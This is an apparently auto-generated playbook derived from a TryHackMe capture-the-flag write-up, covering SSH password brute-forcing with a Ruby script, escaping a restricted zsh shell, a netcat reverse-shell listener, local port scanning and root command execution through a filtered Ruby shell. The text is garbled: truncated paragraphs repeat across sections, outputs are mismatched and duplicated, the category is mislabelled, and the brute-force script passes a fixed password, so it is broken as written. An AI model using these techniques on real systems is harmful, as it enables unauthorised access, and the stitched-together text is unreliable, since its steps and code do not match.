# Red Stone One Carat

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-044EDF59C7B26C2C`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/Red-Stone-One-Carat/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Red-Stone-One-Carat/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Start with SSH bruteforce on user noraj.

## Concept

Start with SSH bruteforce on user noraj.

## Objective

Reproduce the documented solution for Red Stone One Carat and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Service Enumeration
- SSH on Port 22
- Initial Foothold
- Initial Foothold (command 2)

## Tools

netcat, file

## Phases

### enumeration: Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 1 port is opened: Open Ports | Service 22 | OpenSSH 7.6p1 Ubuntu

**Expected:** ╭─root at siunam in ~/ctf/thm/ctf/Red-Stone-One-Carat 2023-01-12 - 8:50:20
╰─○ export RHOSTS={target_ip} 
╭─root at siunam in ~/ctf/thm/ctf/Red-Stone-One-Carat 2023-01-12 - 8:50:28
╰─○ rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt
[...]
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 fee7f2f67465a6ddf294cd45fdf32b2a (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDHVsUg1GJYLWn/T/EkTfAMV4tdmLEiJvPP4cCCbx7hFt3ma0FAQpMMAoXFP12+hePBl
|   256 34a316aab31f83ac91a331b445943cc9 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBJf9gbS/xBNED4k9vQscQ6Xi4VMzkK2M=
|   256 7523c066c72c6e120af704612bc61262 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJ7ai11Zz/i/bAw8SQG0aBJfcYjdIiQQiAXhV8/9b3km
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

### analysis: SSH on Port 22

First, let's prepare the wordlist. In the room's hint, it said: The password contains "bu". Let's use grep to grab all passwords that contain bu:

```bash
╭─root at siunam in ~/ctf/thm/ctf/Red-Stone-One-Carat 2023-01-12 - 10:04:10
╰─○ grep 'bu' /usr/share/wordlists/rockyou.txt > bu_password.txt
```

### exploitation: Initial Foothold

Then, we can write a ruby script to brute force user noraj's password. Found it! Let's SSH into user noraj! Hmm... Looks like we're in a restricted zsh shell! Let's view the environment variables: As you can see, our SHELL variable is /bin/rzsh, which is a restricted zsh shell. After poking around, I found that we can use echo: Armed with above information, we can use echo * and echo .* to list files: The bin/test.rb looks interesting. Let's execute that: Let's break it down: If the number of ar

```ruby
#!/usr/bin/env ruby
require 'rubygems'
require 'net/ssh'
require 'thread'

class Exploit
    def initialize(rhosts)
        @rhosts = rhosts
    end

    def bruteforceSSH(filename, username)

        # Method that connect to target's SSH port
        def connectSSH(username, password)
            begin
                puts "[*] Trying credentials: #{username}:#{password}"

                Net::SSH.start(@rhosts, username, :password => 'test',
                           :auth_methods => ["password"], :port => 22,
                           :non_interactive => true, :timeout => 10 ) do
                    puts "[+] Found valid credentials: #{username}:#{password}"
                end
            # Password is wrong
            rescue Net::SSH::AuthenticationFailed

            end
        end

        # Create a File object
        file = File.open(filename)

        # Read the whole file into one array of lines
        file.readlines.each do |password|
            # For each password, create a new thread to method connectSSH
            thread = Thread.new {connectSSH(username, password)}

            # Sleep 0.5s to prevent rate limiting in SSH
            sleep(0.5)
        end
    end
end

def main()
    rhosts = '{target_ip}'
    username = 'noraj'
    passwordWordlist = 'bu_password.txt'

    objectExploit = Exploit.new(rhosts)
    objectExploit.bruteforceSSH(passwordWordlist, username)
end

if $PROGRAM_NAME == __FILE__
    main()
end
```

**Expected:** ╭─root at siunam in ~/ctf/thm/ctf/Red-Stone-One-Carat 2023-01-12 - 10:20:25
╰─○ ruby bruteforce_ssh.rb
[...]
[+] Found valid credentials: noraj:chesseburger
...
red-stone-one-carat% test.rb Kernel 'system' "/bin/ls -lah"
total 72K
drwxr-xr-x 4 noraj   noraj   4.0K Jan 12 03:28 .
drwxr-xr-x 4 root    root    4.0K May 17  2021 ..
drwxr-xr-x 2 root    root    4.0K May 17  2021 bin
drwx------ 2 noraj   noraj   4.0K Jan 12 03:28 .cache
-rw-r--r-- 1 vagrant vagrant   36 May 17  2021 .hint.txt
-rw-r--r-- 1 vagrant vagrant   37 May 17  2021 user.txt
-rw-rw-r-- 1 noraj   noraj    42K Jan 12 03:28 .zcompdump.red-stone-one-carat.1398
-rw-r--r-- 1 vagrant vagrant   20 May 17  2021 .zshrc
...
╭─root at siunam in ~/ctf/thm/ctf/Red-Stone-One-Carat 2023-01-12 - 11:36:10
╰─○ nc -lnvp 443
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 52508
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
whoami;hostname;id
noraj
red-stone-one-carat
uid=1001(noraj) gid=1001(noraj) groups=1001(noraj)

### exploitation: Initial Foothold (command 2)

Then, we can write a ruby script to brute force user noraj's password. Found it! Let's SSH into user noraj! Hmm... Looks like we're in a restricted zsh shell! Let's view the environment variables: As you can see, our SHELL variable is /bin/rzsh, which is a restricted zsh shell. After poking around, I found that we can use echo: Armed with above information, we can use echo * and echo .* to list files: The bin/test.rb looks interesting. Let's execute that: Let's break it down: If the number of ar

```bash
╭─root at siunam in ~/ctf/thm/ctf/Red-Stone-One-Carat 2023-01-12 - 10:28:06
╰─○ ssh noraj@$RHOSTS
noraj@{target_ip}'s password:
<REDACTED_SECRET> command not found: grep
compdump:136: command not found: mv
red-stone-one-carat% whoami;hostname;id;ip a
zsh: command not found: whoami
zsh: command not found: hostname
zsh: command not found: id
zsh: command not found: ip
red-stone-one-carat% /bin/bash
zsh: /bin/bash: restricted
```

**Expected:** ╭─root at siunam in ~/ctf/thm/ctf/Red-Stone-One-Carat 2023-01-12 - 10:20:25
╰─○ ruby bruteforce_ssh.rb
[...]
[+] Found valid credentials: noraj:chesseburger
...
red-stone-one-carat% test.rb Kernel 'system' "/bin/ls -lah"
total 72K
drwxr-xr-x 4 noraj   noraj   4.0K Jan 12 03:28 .
drwxr-xr-x 4 root    root    4.0K May 17  2021 ..
drwxr-xr-x 2 root    root    4.0K May 17  2021 bin
drwx------ 2 noraj   noraj   4.0K Jan 12 03:28 .cache
-rw-r--r-- 1 vagrant vagrant   36 May 17  2021 .hint.txt
-rw-r--r-- 1 vagrant vagrant   37 May 17  2021 user.txt
-rw-rw-r-- 1 noraj   noraj    42K Jan 12 03:28 .zcompdump.red-stone-one-carat.1398
-rw-r--r-- 1 vagrant vagrant   20 May 17  2021 .zshrc
...
╭─root at siunam in ~/ctf/thm/ctf/Red-Stone-One-Carat 2023-01-12 - 11:36:10
╰─○ nc -lnvp 443
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 52508
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
whoami;hostname;id
noraj
red-stone-one-carat
uid=1001(noraj) gid=1001(noraj) groups=1001(noraj)

### exploitation: Initial Foothold (command 3)

Then, we can write a ruby script to brute force user noraj's password. Found it! Let's SSH into user noraj! Hmm... Looks like we're in a restricted zsh shell! Let's view the environment variables: As you can see, our SHELL variable is /bin/rzsh, which is a restricted zsh shell. After poking around, I found that we can use echo: Armed with above information, we can use echo * and echo .* to list files: The bin/test.rb looks interesting. Let's execute that: Let's break it down: If the number of ar

```bash
red-stone-one-carat% export
HOME=/home/noraj
LANG=en_US.UTF-8
LANGUAGE=en_US:
LOGNAME=noraj
MAIL=/var/mail/noraj
OLDPWD=/home/noraj
PATH=/home/noraj/bin
PWD=<REDACTED_SECRET>
SHELL=/bin/rzsh
SHLVL=1
SSH_CLIENT='{target_ip} 53598 22'
SSH_CONNECTION='{target_ip} 53598 {target_ip} 22'
SSH_TTY=/dev/pts/0
TERM=xterm-256color
USER=noraj
XDG_RUNTIME_DIR=/run/user/1001
XDG_SESSION_ID=25
```

**Expected:** ╭─root at siunam in ~/ctf/thm/ctf/Red-Stone-One-Carat 2023-01-12 - 10:20:25
╰─○ ruby bruteforce_ssh.rb
[...]
[+] Found valid credentials: noraj:chesseburger
...
red-stone-one-carat% test.rb Kernel 'system' "/bin/ls -lah"
total 72K
drwxr-xr-x 4 noraj   noraj   4.0K Jan 12 03:28 .
drwxr-xr-x 4 root    root    4.0K May 17  2021 ..
drwxr-xr-x 2 root    root    4.0K May 17  2021 bin
drwx------ 2 noraj   noraj   4.0K Jan 12 03:28 .cache
-rw-r--r-- 1 vagrant vagrant   36 May 17  2021 .hint.txt
-rw-r--r-- 1 vagrant vagrant   37 May 17  2021 user.txt
-rw-rw-r-- 1 noraj   noraj    42K Jan 12 03:28 .zcompdump.red-stone-one-carat.1398
-rw-r--r-- 1 vagrant vagrant   20 May 17  2021 .zshrc
...
╭─root at siunam in ~/ctf/thm/ctf/Red-Stone-One-Carat 2023-01-12 - 11:36:10
╰─○ nc -lnvp 443
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 52508
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
whoami;hostname;id
noraj
red-stone-one-carat
uid=1001(noraj) gid=1001(noraj) groups=1001(noraj)

### analysis: noraj to root

In the .hint.txt file, it said: Maybe take a look at local services. We can use netstat or ss to list all listening ports: Hmm... Since the target machine has nc, we can leverage that to scan all ports: Found 1 open port: 31547 In here, we could just nc to port 31547, so we're inside a nc session of a nc session: Hmm... Looks like we're inside a ruby pseudo shell. We can try to read file: Umm... Our input is getting filtered? Let's test which characters are filtered: Forbidden character: ()[].'"

```bash
netstat -tunlp
zsh: permission denied: netstat
ss
zsh: permission denied: ss
```

**Expected:** $ %x{id}
uid=0(root) gid=0(root) groups=0(root)
...
$ %x{ls -lah /root}
total 32K
drwx------  4 root    root    4.0K May 17  2021 .
drwxr-xr-x 23 root    root    4.0K May 17  2021 ..
-rw-r--r--  1 root    root    3.1K May 12  2021 .bashrc
drwx------  2 root    root    4.0K May 12  2021 .cache
drwx------  3 root    root    4.0K May 12  2021 .gnupg
-rw-r--r--  1 root    root     148 Aug 17  2015 .profile
-rw-r--r--  1 vagrant vagrant   37 May 17  2021 root.txt
-rwxr-xr--  1 vagrant vagrant  612 May 17  2021 server.rb

### analysis: noraj to root (command 2)

In the .hint.txt file, it said: Maybe take a look at local services. We can use netstat or ss to list all listening ports: Hmm... Since the target machine has nc, we can leverage that to scan all ports: Found 1 open port: 31547 In here, we could just nc to port 31547, so we're inside a nc session of a nc session: Hmm... Looks like we're inside a ruby pseudo shell. We can try to read file: Umm... Our input is getting filtered? Let's test which characters are filtered: Forbidden character: ()[].'"

```bash
nc -zvnw 1 127.0.0.1 1-65535
(UNKNOWN) [127.0.0.1] 31547 (?) open
(UNKNOWN) [127.0.0.1] 22 (ssh) open
```

**Expected:** $ %x{id}
uid=0(root) gid=0(root) groups=0(root)
...
$ %x{ls -lah /root}
total 32K
drwx------  4 root    root    4.0K May 17  2021 .
drwxr-xr-x 23 root    root    4.0K May 17  2021 ..
-rw-r--r--  1 root    root    3.1K May 12  2021 .bashrc
drwx------  2 root    root    4.0K May 12  2021 .cache
drwx------  3 root    root    4.0K May 12  2021 .gnupg
-rw-r--r--  1 root    root     148 Aug 17  2015 .profile
-rw-r--r--  1 vagrant vagrant   37 May 17  2021 root.txt
-rwxr-xr--  1 vagrant vagrant  612 May 17  2021 server.rb

### analysis: noraj to root (command 3)

In the .hint.txt file, it said: Maybe take a look at local services. We can use netstat or ss to list all listening ports: Hmm... Since the target machine has nc, we can leverage that to scan all ports: Found 1 open port: 31547 In here, we could just nc to port 31547, so we're inside a nc session of a nc session: Hmm... Looks like we're inside a ruby pseudo shell. We can try to read file: Umm... Our input is getting filtered? Let's test which characters are filtered: Forbidden character: ()[].'"

```bash
nc 127.0.0.1 31547
$
```

**Expected:** $ %x{id}
uid=0(root) gid=0(root) groups=0(root)
...
$ %x{ls -lah /root}
total 32K
drwx------  4 root    root    4.0K May 17  2021 .
drwxr-xr-x 23 root    root    4.0K May 17  2021 ..
-rw-r--r--  1 root    root    3.1K May 12  2021 .bashrc
drwx------  2 root    root    4.0K May 12  2021 .cache
drwx------  3 root    root    4.0K May 12  2021 .gnupg
-rw-r--r--  1 root    root     148 Aug 17  2015 .profile
-rw-r--r--  1 vagrant vagrant   37 May 17  2021 root.txt
-rwxr-xr--  1 vagrant vagrant  612 May 17  2021 server.rb

### analysis: Rooted

root.txt:

```bash
%x{cat /root/*}
<REDACTED_FLAG>[...]
```

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/Red-Stone-One-Carat/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Red-Stone-One-Carat/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
